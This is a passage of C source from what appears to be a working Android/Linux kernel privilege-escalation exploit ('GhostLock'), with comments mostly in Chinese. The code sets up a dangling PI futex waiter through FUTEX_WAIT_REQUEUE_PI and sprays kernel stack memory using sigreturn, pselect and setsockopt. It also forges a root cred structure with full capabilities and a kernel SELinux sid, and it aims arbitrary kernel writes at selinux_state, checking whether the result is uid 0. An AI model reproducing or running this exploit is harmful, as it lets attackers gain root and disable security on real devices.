            g_stack_base = _sb0; g_e_est = _sb0 + 0x3c38;
            { char _m[96]; snprintf(_m, sizeof _m, "sb-abs(w_thr)=%llx", (unsigned long long)_sb0); mark(_m); }
        } else mark("sb-abs rejected(not 16K aligned)");
    }
    pin_cpu(getenv("G12_W_CPU") ? atoi(getenv("G12_W_CPU")) : 4);
    if (!getenv("G12_SKIP_LEAK") && !getenv("G12_SB_ABS")) {
        if (getenv("G12_LEAK_VERIFY")) leak_own_stack_verify();   /* ★A330: 双次一致才采用 */
        else leak_own_stack();
        {   /* ★A344: 把泄漏结果落到 /sdcard（重启不清），便于与 KP 里的 x3(=bits+0x50) 对照 */
            int _bf = open("/sdcard/gl_base.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            if (_bf >= 0) { char _bb[64]; int _bl = snprintf(_bb, sizeof _bb, "base=%llx bits=%llx\n",
                    (unsigned long long)g_stack_base, (unsigned long long)(g_stack_base + 0x3cd8));
                write(_bf, _bb, (size_t)_bl); fsync(_bf); close(_bf); }
        }
    }
    __sync_synchronize();
    lock_pi(&fs->Bf);            /* Bf stays owned by W: trigger target */
    g_w_owns_bf = 1;
    __sync_synchronize();
    /* 2021: G12_NO_M2=1 — do NOT take M2. Then H_B is the ONLY pi waiter in
     * W->pi_waiters, so orig_waiter == task_top_pi_waiter(W) holds and the
     * chain keeps requeue=true (see PROJECT_STATE §二〇二〇). */
    if (!getenv("G12_NO_M2")) lock_pi(&fs->M2);
    g_w_owns_m2 = 1;
    __sync_synchronize();

    waitv(&g_w_queued);
    g_t_wq = now_ms();                       /* ★A195: W 即将进 futex 的时刻 */
    /* 2009: G12_W_TIMEOUT_MS makes W end via TIMEOUT instead of wake-up.
     * The timeout path has a different cleanup branch and may leave
     * pi_blocked_on dangling (see PROJECT_STATE §二〇〇八). */
    {
        struct timespec _ts;
        const char *_tm = getenv("G12_W_TIMEOUT_MS");
        if (_tm && _tm[0]) {
            long _ms = strtol(_tm, NULL, 0);
            if (getenv("G12_W_TIMEOUT_ABS")) {          /* ★A425: 绝对时刻（本路径按绝对解释） */
                clock_gettime(CLOCK_REALTIME, &_ts);
                _ts.tv_sec += _ms / 1000; _ts.tv_nsec += (_ms % 1000) * 1000000L;
                if (_ts.tv_nsec >= 1000000000L) { _ts.tv_sec++; _ts.tv_nsec -= 1000000000L; }
            } else {
                _ts.tv_sec = _ms / 1000; _ts.tv_nsec = (_ms % 1000) * 1000000L;
            }
            r = fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &_ts, &fs->L, 0);
        } else {
            if (getenv("G12_SIG_KILL")) {           /* ★A190: 预先装 SIGUSR2 handler，供 main 打断 futex */
        struct sigaction sk; memset(&sk, 0, sizeof sk);
        sk.sa_sigaction = gl_sig; sk.sa_flags = SA_SIGINFO; sigemptyset(&sk.sa_mask);
        sigaction(SIGUSR2, &sk, NULL);
    }
    r = fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, NULL, &fs->L, 0);
        }
    }
    g_w_ret = r;
    g_w_returned = 1; __sync_synchronize();   /* ★A191: 先置位，再喷涂+park（否则 main 认为 W 没返回） */
    if (getenv("G12_SIG_SPRAY")) {                 /* ★A173: sigreturn 512B 喷涂 + park */
        struct sigaction sa; memset(&sa, 0, sizeof sa);
        sa.sa_sigaction = gl_sig; sa.sa_flags = SA_SIGINFO;
        sigemptyset(&sa.sa_mask);
        sigaction(SIGUSR1, &sa, NULL);
        g_sig_fill = getenv("G12_SIG_FILL") ? 1 : 0;
        { const char *_sp = getenv("G12_SIG_V0"); if (_sp && _sp[0]) g_sig_payload[0] = strtoull(_sp, NULL, 0); }
        /* ★A176: shift=10 ⇒ vregs[10..19] 对应 waiter word 0..9 */
        { const char *e;
          /* ★A182: 实测 vregs[k] → waiter word (k-3)（设备 KP 证据） */
          e=getenv("G12_SIG_PC");   if(e&&e[0]) g_sig_payload[3]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_RIGHT");if(e&&e[0]) g_sig_payload[4]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_LEFT"); if(e&&e[0]) g_sig_payload[5]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_PIPC"); if(e&&e[0]) g_sig_payload[6]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_PIR");  if(e&&e[0]) g_sig_payload[7]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_PIL");  if(e&&e[0]) g_sig_payload[8]=strtoull(e,NULL,0);
          if (getenv("G12_SIG_TASK_SLAB")) {   /* ★A186: owner 用泄漏的 current（slab 众数） */
              unsigned long _t = g_cur ? g_cur : g_slab_cur;
              if (_t) g_sig_payload[9] = _t;
              { char _b[64]; snprintf(_b, sizeof _b, "sig-task cur=%#lx slab=%#lx", (unsigned long)g_cur, (unsigned long)g_slab_cur); mark(_b); }
          }
          e=getenv("G12_SIG_TASK"); if(e&&e[0]) g_sig_payload[9]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_LOCK_SB");   /* ★A184: lock = g_stack_base + off（默认 waiter+0x18） */
          if(e&&e[0]) g_sig_payload[10]=g_stack_base+(unsigned long)strtoull(e,NULL,0);
          e=getenv("G12_SIG_LOCK"); if(e&&e[0]) g_sig_payload[10]=strtoull(e,NULL,0);
          e=getenv("G12_SIG_PRIO"); if(e&&e[0]) g_sig_payload[11]=strtoull(e,NULL,0);
          if (getenv("G12_SIG_CLEAN1")) {   /* A252: sigreturn 喷涂装 CLEAN1（无字段校验）
                                             * waiter = g_stack_base+0x3ce0; word w -> payload[w+3] */
              unsigned long _wa = g_stack_base + g_waiter_off;
              unsigned long _lk = _wa + 0x50UL;
              unsigned long _X  = _wa + 0xa0UL;
              if (!getenv("G12_SIG_PC"))    g_sig_payload[3] = g_pc;      /* \u9ed8\u8ba4\u7528 run_stage \u7684 pc\uff08\u5df2\u5e26 slide\uff09 */
              if (!getenv("G12_SIG_RIGHT")) g_sig_payload[4] = g_right;   /* \u9ed8\u8ba4\u7528 run_stage \u7684 right */
              g_sig_payload[5] = 0;
              g_sig_payload[6] = g_sig_payload[7] = g_sig_payload[8] = 0;
              g_sig_payload[9] = 0;
              g_sig_payload[10] = _lk;
              g_sig_payload[11] = 110;
              g_sig_payload[12] = 0;
              g_sig_payload[13] = 0; g_sig_payload[14] = 0;
              g_sig_payload[15] = _X;
              g_sig_payload[16] = _X;
              g_sig_payload[17] = g_cur;
              g_sig_payload[23] = 0; g_sig_payload[24] = 0; g_sig_payload[25] = 0;
              g_sig_payload[30] = _lk;
              g_sig_payload[31] = 50;
              { char _b[96]; snprintf(_b, sizeof _b, "clean1-spray wa=%#lx lk=%#lx X=%#lx cur=%#lx",
                                      _wa, _lk, _X, (unsigned long)g_cur); mark(_b); }
          }
          /* \u2605A194: 直接写 waiter word 10..15（假 rt_mutex 放 waiter+0x50，owner=0） */
          { static const char *const _wn[6] = {"G12_SIG_W10","G12_SIG_W11","G12_SIG_W12",
                                               "G12_SIG_W13","G12_SIG_W14","G12_SIG_W15"};
            int _i; for (_i = 0; _i < 6; _i++) { const char *_e = getenv(_wn[_i]);
                if (_e && _e[0]) g_sig_payload[13 + _i] = strtoull(_e, NULL, 0); } } }
        raise(SIGUSR1);                             /* handler 改 vregs → 返回触发 rt_sigreturn */
        if (getenv("G12_SELF_TRIG")) {              /* ★A200: 由 W **自己** 触发链 ⇒ 崩溃 dump 的是 W 的栈，
                                                     *         可直接量出 pt_regs/喷涂 与 rt_waiter 的几何关系 */
            struct { unsigned int size, policy; unsigned long long flags; int nice; unsigned int priority;
                     unsigned long long rt, dl, period; } _sa;
            memset(&_sa, 0, sizeof _sa);
            _sa.size = (unsigned int)sizeof _sa; _sa.policy = 3; _sa.nice = 19;
            { char _b[64]; snprintf(_b, sizeof _b, "spray-applied base=%#lx", (unsigned long)g_stack_base); mark(_b); }
            errno = 0;
            { long _rr = syscall(274, tid_of(), &_sa, 0);
              char _b[96]; snprintf(_b, sizeof _b, "self-trig ret=%ld errno=%d", _rr, errno); mark(_b); }
        }
        if (getenv("G12_SIG_SPIN")) {               /* \u2605A194: pause() 是 syscall ⇒ 会重压 pt_regs 冲掉喷涂 */
            g_w_stamped = 1; __sync_synchronize();
            for (;;) __asm__ __volatile__("yield" ::: "memory");
        }
        /* ★A187: raise 与 park 之间不得有 syscall；park 用 pause()（真阻塞、浅帧），
         *        且此后**绝不进入 stamp_waiter()**（它的 syscall 会冲掉喷涂） */
        if (getenv("G12_PARK_SPIN")) {   /* A283: 纯用户态自旋 park —— pause() 的调度器帧会覆盖 waiter+0x00..0x27 */
            if (getenv("G12_FX2_UID")) {   /* ★A327: W 补喷（清掉 pc clobber 的 uid）→ 放行 main 的 getuid() → 写文件 */
                while (!g_fx2_go) __asm__ __volatile__("yield" ::: "memory");
                if (getenv("G12_FX2_RESPRAY")) {
                    long _nf = 320; size_t _sz = 40;
                    unsigned char *_z = (unsigned char *)calloc(1, _sz * 3);
                    if (_z) { int _r2; struct timeval _tv; _tv.tv_sec = 0; _tv.tv_usec = 0;
                        for (_r2 = 0; _r2 < 1; _r2++)
                            syscall(SYS_pselect6, (int)_nf, _z, _z + _sz, _z + 2 * _sz, &_tv, (void *)0);
                        free(_z); }
                }
                { int _lf = open("/sdcard/gl_w.txt", O_WRONLY | O_CREAT | O_APPEND, 0644);
                  if (_lf >= 0) { const char *_m2 = "got_go,resprayed\n"; write(_lf, _m2, 19); fsync(_lf); close(_lf); } }
                if (getenv("G12_FX_TWO_ERASE")) {   /* ★A366: 等第二次触发前的重喷请求 */
                    /* 说明：ok2 置位后由 main 打第二发，然后 main 设置 g_fx2_uid；
                     * 本线程随后（下方原有逻辑）读 /proc 取证 */
                    int _w3; g_fx2_ok = 1; __sync_synchronize();
                    for (_w3 = 0; _w3 < 500000 && !g_fx2_go2; _w3++) __asm__ __volatile__("yield" ::: "memory");
                    g_fx_phase = 2;
                    /* 用 phase2 payload 重喷一次（FX1 的 stamp 会读 g_fx_phase） */
                    { long _nf2 = 320; size_t _sz2 = 40;
                      unsigned char *_z2b = (unsigned char *)calloc(1, _sz2 * 3);
                      if (_z2b) { int _r3; struct timeval _tv2; _tv2.tv_sec = 0; _tv2.tv_usec = 0;
                          /* 复刻 FX1 的写入：只填 tree 字段（parent=bits+0xbc, child=0） */
                          *(uint64_t *)(_z2b + 0x08) = (uint64_t)(g_fx_bits + 0xc0) + 4ULL - 8ULL;
                          *(uint64_t *)(_z2b + 0x10) = 0;
                          *(uint64_t *)(_z2b + 0x18) = 0;
                          *(uint64_t *)(_z2b + 0x38) = (uint64_t)g_task;
                          *(uint64_t *)(_z2b + 0x40) = g_fx_bits + 0x50;
                          *(uint32_t *)(_z2b + 0x48) = 110;
                          *(uint64_t *)(_z2b + 0x68) = g_fx_bits + 0x08;
                          for (_r3 = 0; _r3 < 1; _r3++)
                              syscall(SYS_pselect6, (int)_nf2, _z2b, _z2b + _sz2, _z2b + 2 * _sz2, &_tv2, (void *)0);
                          free(_z2b); }
                      g_fx2_ok2 = 1; __sync_synchronize(); }
                } else { g_fx2_ok = 1; __sync_synchronize(); }
                { int _w2; (void)_w2;
                  /* ★A343: DEFEX 挂在 defex_syscall_enter ⇒ main **不能再发任何 syscall**（连 getuid 也会爆）
                   * ⇒ 由 W（凭据未变）读 main 的 /proc/<pid>/status 取证 */
                  { char _pn[64], _buf[512]; int _pf, _pn2;
                    snprintf(_pn, sizeof _pn, "/proc/%d/status", (int)getpid());
                    _pf = open(_pn, O_RDONLY); _pn2 = 0;
                    if (_pf >= 0) { _pn2 = (int)read(_pf, _buf, sizeof _buf - 1); close(_pf); }
                    if (_pn2 > 0) { _buf[_pn2] = 0; }
                    { int _lf2 = open("/sdcard/gl_w.txt", O_WRONLY | O_CREAT | O_APPEND, 0644);
                      if (_lf2 >= 0) { char _m3[256]; int _l3 = snprintf(_m3, sizeof _m3, "status_len=%d first=%s\n", _pn2, _pn2 > 0 ? _buf : "(empty)");
                          if (_l3 > 250) _l3 = 250; write(_lf2, _m3, (size_t)_l3); fsync(_lf2); close(_lf2); } }
                    { int _fd2 = open("/data/local/tmp/fx2_uid.txt", O_WRONLY | O_CREAT | O_TRUNC, 0644);
                      if (_fd2 >= 0) {
                          char *_u = strstr(_buf, "Uid:");
                          char _o[256]; int _l2;
                          if (_u) { char *_nl = strchr(_u, '\n'); if (_nl) *_nl = 0;
                              _l2 = snprintf(_o, sizeof _o, "%s\n", _u); }
                          else _l2 = snprintf(_o, sizeof _o, "uid=%d (no Uid line)\n", (int)g_fx2_uid);
                          write(_fd2, _o, (size_t)_l2); close(_fd2); }
                    }
                  } }
            }
            if (!getenv("G12_STAMP_FX1") && !getenv("G12_STAMP_FX4")) {   /* ★A405: FX1/FX4 都要先喷涂再 park */
                g_w_stamped = 1; __sync_synchronize();
                for (;;) __asm__ __volatile__("yield" ::: "memory"); } }
        for (;;) pause();
    }
    /* 2028: release M2 so W->pi_waiters holds ONLY H_B's waiter (leftmost). */
    if (getenv("G12_UNLOCK_M2") && !getenv("G12_NO_M2")) unlock_pi(&fs->M2);
    g_w_returned = 1;
    __sync_synchronize();

    /* no syscall between the requeue and the deliberate stack write */
    waitv(&g_stamp_go);
    /* ★A619: 泄漏放在 R1 之后、盖章之前 —— 放在线程开头会拖慢 R1 导致 r1-failed。*/
    if (getenv("G12_TASK_ADD")) {   /* ★A669: 直接指定候选 task 地址（写验证用） */
        g_task = (uint64_t)strtoull(getenv("G12_TASK_ADD"), NULL, 0);
        { char _m[96]; snprintf(_m, sizeof _m, "task-add gtask=%llx", (unsigned long long)g_task); mark(_m); }
    }
    if (getenv("G12_LEAK_IN_W")) {
        int ok = 0;
        if (!ok) ok = leak_current_v4();
        if (!ok) ok = leak_current_v2();
        if (!ok) ok = leak_current();
        { char _m[128]; snprintf(_m, sizeof _m, "w-leak(late) ok=%d gcur=%llx", ok,
            (unsigned long long)g_cur); mark(_m); }
        /* ★A652b: 定向采样（G12_GU_SAMPLE）得到的就是**本进程 gu 线程**的 task，
         * 必须在这里回写 g_task —— main 早在 4409 行就定过 g_task 了，之后没人再更新，
         * 这正是"写入落到别的 task"的根因。*/
        /* ★A656: 不再要求 ok==1 —— g_cur 来自整进程 perf 采样（pid=0），
         * 非零就一定是本进程某个线程的 task（他进程指针不会恰好通过筛选）。
         * 之前的 ok 门槛让 g_task 一直停在来历不明的回退值上，这就是"总打到别人"的直接原因。*/
        if (g_cur && getenv("G12_TASK_FROM_CUR")) {
            g_task = g_cur;
            { char _m2[128]; snprintf(_m2, sizeof _m2, "gtask-relink gtask=%llx (from W leak)",
                (unsigned long long)g_task); mark(_m2); }
        }
    }
    if (getenv("G12_PRE_STAMP_MARK")) mark("w-pre-stamp");   /* ★A556: 默认关闭——它会改变喷涂前的栈/syscall 序列 */
    stamp_waiter();
    if (getenv("G12_STAMP_FX1") || getenv("G12_STAMP_FX4") || getenv("G12_CLEAN1")) {   /* ★A460: CLEAN1 也必须喷涂后纯自旋，否则 pause() 的调度器帧会覆盖喷涂区 */
        g_w_stamped = 1; __sync_synchronize();
        if (getenv("G12_W_VERIFY")) {   /* ★A586: 等 main 触发完成后，由 W 自己读 uid（链围绕 W 的 task） */
            while (!g_verify_go) __asm__ __volatile__("yield" ::: "memory");
            { int _uf = (int)syscall(SYS_getuid);
              if (g_ev) { g_ev[4] = 0x47530000u | ((unsigned)_uf & 0xffffu); g_ev[5] = 0x57565756u; __sync_synchronize(); }
              /* ★A653: 无条件打印 W 线程自己的 uid —— 以前只在 uid!=0 时打印，
               * 于是"W 的 cred 被换掉（uid=0）"这种情况永远看不到日志，是一个致命的观测盲区。*/
              { char _ba[96]; snprintf(_ba, sizeof _ba, "w-uid=%d %s", _uf, _uf == 0 ? "SUCCESS" : ""); mark(_ba); }
              if (_uf != 0) { char _bf[96]; snprintf(_bf, sizeof _bf, "w-verify getuid=%d (0=SUCCESS)", _uf); mark(_bf); }
              if (_uf == 2000) {   /* ★A595: 只有 uid 未变时才允许 open/read（假 cred 下会崩在 SELinux） */
            char _pf[64], _bb[256]; int _fd, _n2;
              snprintf(_pf, sizeof _pf, "/proc/%d/status", (int)getpid());
              _fd = open(_pf, O_RDONLY); _n2 = 0;
              if (_fd >= 0) { _n2 = (int)read(_fd, _bb, sizeof _bb - 1); close(_fd); }
              if (_n2 > 0) { char *_u; _bb[_n2] = 0;
                  _u = strstr(_bb, "Uid:");
                  if (_u) { char *_nl = strchr(_u, '\n'); if (_nl) *_nl = 0; mark(_u); } } }
              }
        }
        for (;;) __asm__ __volatile__("yield" ::: "memory"); }
    /* A259: **stamp 之后绝不能有任何 syscall**（mark=open/write/fsync 会覆盖刚涂的栈区）
     * 需要看返回值时显式开 G12_STAMP_MARK=1（仅调试，会破坏喷涂） */
    if (getenv("G12_STAMP_MARK")) { char _b[96]; snprintf(_b, sizeof _b,
            "stamp-ret=%d rr=%d errno=%d sb=%#llx", g_stamp_ret, g_stamp_rr, g_stamp_errno,
            (unsigned long long)g_stack_base); mark(_b); }
    if (getenv("G12_SELF_TRIG2")) {   /* A258: MCAST 喷涂后由 W 自己触发链 ⇒ 崩溃 dump 的是 W 的栈 */
        struct { unsigned int size, policy; unsigned long long flags; int nice;
                 unsigned int priority; unsigned long long rt, dl, period; } _sa2;
        memset(&_sa2, 0, sizeof _sa2);
        _sa2.size = (unsigned int)sizeof _sa2; _sa2.policy = 3; _sa2.nice = 19;
        errno = 0;
        { long _rr = syscall(274, tid_of(), &_sa2, 0);
          if (_rr) { } }
    }
    g_w_stamped = 1;
    __sync_synchronize();
    /* ★2603: G12_FAST_TRIG=1 —— stamp 完成后立刻触发 H_B，
     * 去掉主线程中转（原来中间有 [tid] 打印 / setpriority 等），
     * 压缩 stamp→trigger 的时序窗口 */
    if (getenv("G12_FAST_TRIG")) { g_hb_go = 1; __sync_synchronize(); }

    /* waits for stage_cleanup()'s request, then drops this task's dangling
     * pi_blocked_on - after the trigger window, which needs the forged node
     * still in place */
    {
        int seen = 0;
        for (;;) {
            if (fs->cl_req != seen) {
                seen = fs->cl_req;
                dangle_drop(fs);
            }
        }
    }
    return NULL;
}

static volatile unsigned char *g_prog;

/* Syscall-free progress channel: main only stores into a MAP_SHARED page, the
 * watcher thread does the actual file I/O, so a panic still leaves the last
 * reached step behind. */
static void *prog_thr(void *a)
{
    unsigned char last = 0;
    char b[64];
    (void)a;
    if (!g_prog) return NULL;
    for (;;) {
        unsigned char c = g_prog[0];
        if (c != last) {
            last = c;
            snprintf(b, sizeof(b), "prog=%c%c", c, (char)0);
            mark(b);
        }
        ms(50);
    }
    return NULL;
}

static void prog_open(void)
{
    int fd = open("/data/local/tmp/prog", O_RDWR | O_CREAT, 0644);
    if (fd < 0) { printf("[!] prog open errno=%d\n", errno); return; }
    if (ftruncate(fd, 4096) < 0) { printf("[!] prog truncate errno=%d\n", errno); }
    g_prog = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (g_prog == MAP_FAILED) { g_prog = NULL; printf("[!] prog mmap errno=%d\n", errno); }
    if (g_prog) g_prog[0] = 0;
    close(fd);
}

static volatile int g_logger_stop;

static void *logger_thr(void *a)
{
    char b[64];
    int i;
    (void)a;
    for (i = 0; i < 40 && !g_logger_stop; i++) {
        ms(200);
        snprintf(b, sizeof(b), "tick%02d", i);
        mark(b);
    }
    return NULL;
}

static void *hb_thr(void *a)
{
    {   /* 2175: H_B 自己落 tid，供 trace 采样 */
        int f = open("/data/local/tmp/gl_hbtid", O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (f >= 0) { char b[32]; int n = snprintf(b, sizeof b, "%d\n", (int)syscall(SYS_gettid));
                      if (write(f, b, n) > 0) fsync(f); close(f); }
    }
    (void)a;
    g_tid_hb = tid_of();
    pin_cpu(getenv("G12_HB_CPU") ? atoi(getenv("G12_HB_CPU")) : 5);
    waitv(&g_hb_go);
    g_hb_started = 1;
    __sync_synchronize();
    if (getenv("G12_PS_IN_HB"))
        ps_spray(getenv("G12_PS_FILL") ? (uint64_t)strtoull(getenv("G12_PS_FILL"), NULL, 0) : g_right,
                 getenv("G12_PS_N") ? strtol(getenv("G12_PS_N"), NULL, 0) : 1024);
    if (getenv("G12_HB_PS_AFTER")) {
        long ms = getenv("G12_HB_TO_MS") ? strtol(getenv("G12_HB_TO_MS"), NULL, 0) : 200;
        g_hb_ret = lock_pi_to(&g_fs->Bf, ms);          /* â2645: è¶æ¶è¿å â å¸§è¢«åæ¶ */
        ps_spray(getenv("G12_PS_FILL") ? (uint64_t)strtoull(getenv("G12_PS_FILL"), NULL, 0) : g_right,
                 getenv("G12_PS_N") ? strtol(getenv("G12_PS_N"), NULL, 0) : 1024);   /* åä¸çº¿ç¨ååé£ä¸ªå¸§ */
    } else {
        g_hb_ret = lock_pi(&g_fs->Bf);     /* FULL chainwalk consumer */
    }
    g_hb_done = 1;
    __sync_synchronize();
    return NULL;
}

/* ---------------- main ---------------------------------------------- */

/* Read /sys/fs/selinux/enforce (world readable) so the exploit can verify for
 * itself whether the selinux_state write actually landed.  A stage has been
 * observed to complete without the rb_erase_cached write taking effect, so the
 * three writes are verified and retried instead of assumed. */
static uint64_t env_u64(const char *n, uint64_t d)
{
    const char *v = getenv(n);
    return (v && v[0]) ? (uint64_t)strtoull(v, NULL, 0) : d;
}

static int selinux_enforcing(void)
{
    char b[8];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    ssize_t n;

    if (fd < 0) return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    return (b[0] == '0') ? 0 : 1;
}

/* ★A313: springboard —— 多一层 0x20 字节栈帧，把 do_ip_setsockopt 的 gsr 下移 0x20，
 * 使 waiter - gsr = 0xa0（与参考实现 z3q 的几何一致，family 字段就不再压 rb_right） */
static __attribute__((noinline)) int spring_setsockopt(int fd, int lvl, int opt, void *val, unsigned len)
{
    volatile unsigned long pad[4];
    int r;
    pad[0] = (unsigned long)len; pad[1] = (unsigned long)val;
    pad[2] = (unsigned long)fd;
    r = setsockopt(fd, lvl, opt, val, len);
    pad[3] = (unsigned long)r;
    return r;
}
static int run_stage(uint64_t pc, uint64_t right);

/* One full GhostLock stage: create the dangling waiter and trigger the
 * rb_erase_cached write  *(right) = pc  (plus the collateral *(pc+8) = right).
 * Returns 0 on success.  W is left spinning so its stack stays mapped. */
/* A245: fake cred 载体进程 —— 自泄漏栈基 → MCAST 把 cred 写进自己的内核栈 → 纯用户态自旋
 * cred 布局（4.19）：usage@0 uid@4 gid@8 suid@0xc sgid@0x10 euid@0x14 egid@0x18
 *                    fsuid@0x1c fsgid@0x20 securebits@0x24
 *                    cap_inh@0x28 cap_permitted@0x30 cap_effective@0x38 cap_bset@0x40 cap_ambient@0x48
 *                    user@0x60 user_ns@0x68 group_info@0x70 security@0x78
 * 载体落点 = g_stack_base + 0x3c60 + 0x40（与 stamp_waiter 同一个 syscall 深度） */
static int do_credstamp(void)
{
    unsigned char buf[0x200];
    struct sockaddr_in sad;
    unsigned int itf = 0; unsigned short af = 2;
    uint64_t user_ns = getenv("G12_CRED_USER_NS") ? strtoull(getenv("G12_CRED_USER_NS"), NULL, 0) : 0;
    uint64_t security = getenv("G12_CRED_SECURITY") ? strtoull(getenv("G12_CRED_SECURITY"), NULL, 0) : 0;
    uint64_t user = getenv("G12_CRED_USER") ? strtoull(getenv("G12_CRED_USER"), NULL, 0) : 0;
    uint64_t grp = getenv("G12_CRED_GROUP_INFO") ? strtoull(getenv("G12_CRED_GROUP_INFO"), NULL, 0) : 0;
    int s, r;
    leak_own_stack();
    if (!g_stack_base) { printf("[credstamp] stack leak failed\n"); return 1; }
    memset(buf, 0, sizeof buf);
    /* ---- 全新布局（A246）：cred@0x00(128B) / blob@0x80 / fake user_ns@0x88(uid_map@gid_map)
     *      全部自控 ⇒ **不再需要任何读** ---- */
    {
        unsigned char *c = buf + 0x00;
        *(uint32_t *)(c + 0x00) = 0x400;              /* usage */
        *(uint32_t *)(c + 0x30) = 0x3ffffffffffULL & 0xffffffff;   /* cap_permitted 低 */
        *(uint64_t *)(c + 0x30) = 0x3ffffffffffULL;   /* cap_permitted */
        *(uint64_t *)(c + 0x38) = 0x3ffffffffffULL;   /* cap_effective */
        *(uint64_t *)(c + 0x40) = 0x3ffffffffffULL;   /* cap_bset      */
        *(uint64_t *)(c + 0x68) = g_stack_base + 0x3c60 + 0x88;    /* user_ns -> fake */
        *(uint64_t *)(c + 0x78) = g_stack_base + 0x3c60 + 0x80;    /* security -> blob */
    }
    *(uint32_t *)(buf + 0x80) = 1;                    /* blob.osid */
    *(uint32_t *)(buf + 0x84) = 1;                    /* blob.sid  = SECINITSID_KERNEL */
    {   /* fake struct user_namespace @0x88：identity maps（uid_map@+0, gid_map@+0x40） */
        unsigned char *ns = buf + 0x88;
        /* uid_map: nr_extents=1, extent[0]={first=0,lower_first=0,count=1} */
        *(uint32_t *)(ns + 0x00) = 1;
        *(uint32_t *)(ns + 0x04) = 0;
        *(uint32_t *)(ns + 0x08) = 0;
        *(uint32_t *)(ns + 0x0c) = 1;
        /* gid_map 同理（ns+0x40） */
        *(uint32_t *)(ns + 0x40) = 1;
        *(uint32_t *)(ns + 0x44) = 0;
        *(uint32_t *)(ns + 0x48) = 0;
        *(uint32_t *)(ns + 0x4c) = 1;
    }
    /* ---- A250: 改用 pselect（无字段校验，240B 全可控）----
     * 落点：core_sys_select 的 stack_fds ≈ base + G12_PS_BUF（默认 0x3cc8，QEMU 实测值）
     * cred@+0x00(128B) / blob@+0x80 / user_ns@+0x90(uid_map@gid_map)；buf+0x8c 留非零给"源地址" */
    {
        struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
        long nfds = 640;                    /* 3*80 = 240B ≤ 256B ⇒ 留在栈上 */
        size_t sz = (size_t)(((nfds + 63) / 64) * 8);
        unsigned char *fs = (unsigned char *)calloc(1, sz * 3);
        struct rlimit rl; rl.rlim_cur = (rlim_t)(nfds + 4096); rl.rlim_max = rl.rlim_cur;
        setrlimit(RLIMIT_NOFILE, &rl);
        if (!fs) { printf("[credstamp] calloc failed\n"); return 1; }
        *(uint32_t *)(fs + 0x00) = 0x400;                    /* cred.usage */
        *(uint64_t *)(fs + 0x30) = 0x3ffffffffffULL;         /* cap_permitted */
        *(uint64_t *)(fs + 0x38) = 0x3ffffffffffULL;         /* cap_effective */
        *(uint64_t *)(fs + 0x40) = 0x3ffffffffffULL;         /* cap_bset */
        *(uint64_t *)(fs + 0x68) = g_stack_base + 0x3cc8 + 0x90;   /* cred.user_ns -> fake */
        *(uint64_t *)(fs + 0x78) = g_stack_base + 0x3cc8 + 0x80;   /* cred.security -> blob */
        *(uint32_t *)(fs + 0x80) = 1; *(uint32_t *)(fs + 0x84) = 1;/* blob osid/sid = 1 */
        *(uint32_t *)(fs + 0x8c) = 0x7f000001UL;             /* 占位（无害） */
        /* fake user_namespace @0x90 : identity uid_map/gid_map */
        *(uint32_t *)(fs + 0x90) = 1; *(uint32_t *)(fs + 0x94) = 0;
        *(uint32_t *)(fs + 0x98) = 0; *(uint32_t *)(fs + 0x9c) = 1;
        *(uint32_t *)(fs + 0xd0) = 1; *(uint32_t *)(fs + 0xd4) = 0;
        *(uint32_t *)(fs + 0xd8) = 0; *(uint32_t *)(fs + 0xdc) = 1;
        { long k; for (k = 0; k < nfds; k++) if (open("/dev/null", O_RDONLY) < 0) break; }
        errno = 0;
        r = (int)syscall(SYS_pselect6, (int)nfds, fs, fs + sz, fs + 2*sz, &tv0, (void *)0);
        printf("[credstamp] pselect ret=%d errno=%d\n", r, errno);
        free(fs);
    }
    {   /* 把地址落盘，供 main 进程读取 */
        int f = open("/data/local/tmp/gl_cred_addr", O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (f >= 0) { char b[64]; int n = snprintf(b, sizeof b, "%llx %llx\n",
                          (unsigned long long)(g_stack_base + 0x3cc8 + 0x00),
                          (unsigned long long)(g_stack_base + 0x3cc8 + 0x80));
                      if (write(f, b, n) > 0) fsync(f); close(f); }
    }
    for (;;) __asm__ __volatile__("yield" ::: "memory");   /* 纯用户态自旋 */
    return 0;
}

static int run_stage(uint64_t pc, uint64_t right)
{
    /* Each stage gets its own futex words: a stage leaves its H_B blocked on
     * its Bf forever, and that lingering waiter sits in that stage's W's
     * pi_waiters tree.  Reusing the same addresses across stages would put
     * the old waiter into the next stage's trigger lock and break the requeue
     * condition (top_waiter != task_top_pi_waiter), so no write would happen. */
    static struct fset fss[32];
    static int nfs;
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    if (nfs >= 32) { printf("[!] stage: out of futex slots\n"); return 1; }
    g_fs = &fss[nfs++];
    g_fs->L = g_fs->L2 = g_fs->M1 = g_fs->M2 = g_fs->Bf = g_fs->K = 0;
    g_fs->cl_req = g_fs->cl_done = g_fs->cl_ret = 0;
    g_t0_ms = now_ms(); g_t_wq = 0;          /* ★A195 */

    g_pc = pc;
    { const char *_rc = getenv("G12_RIGHT_FROM_CUR");
      if (_rc && _rc[0]) { g_right = g_cur + (uint64_t)strtoull(_rc, NULL, 0);
        printf("[cur+] g_cur=0x%llx off=0x%llx right=0x%llx\n",
               (unsigned long long)g_cur, (unsigned long long)strtoull(_rc,NULL,0),
               (unsigned long long)g_right); }
      else g_right = right;
      if (!g_cur && g_slab_cur) g_cur = g_slab_cur;   /* ★2380: 兜底 */ }

    g_h_locked = g_h_unlock = 0;
    g_t1_go = g_t1_owns_l = g_t1_blocked_m1 = 0; g_t1_ret = g_t1_done = 0;
    g_t2_go = g_t2_owns_m1 = g_t2_done = 0; g_t2_ret = 0;
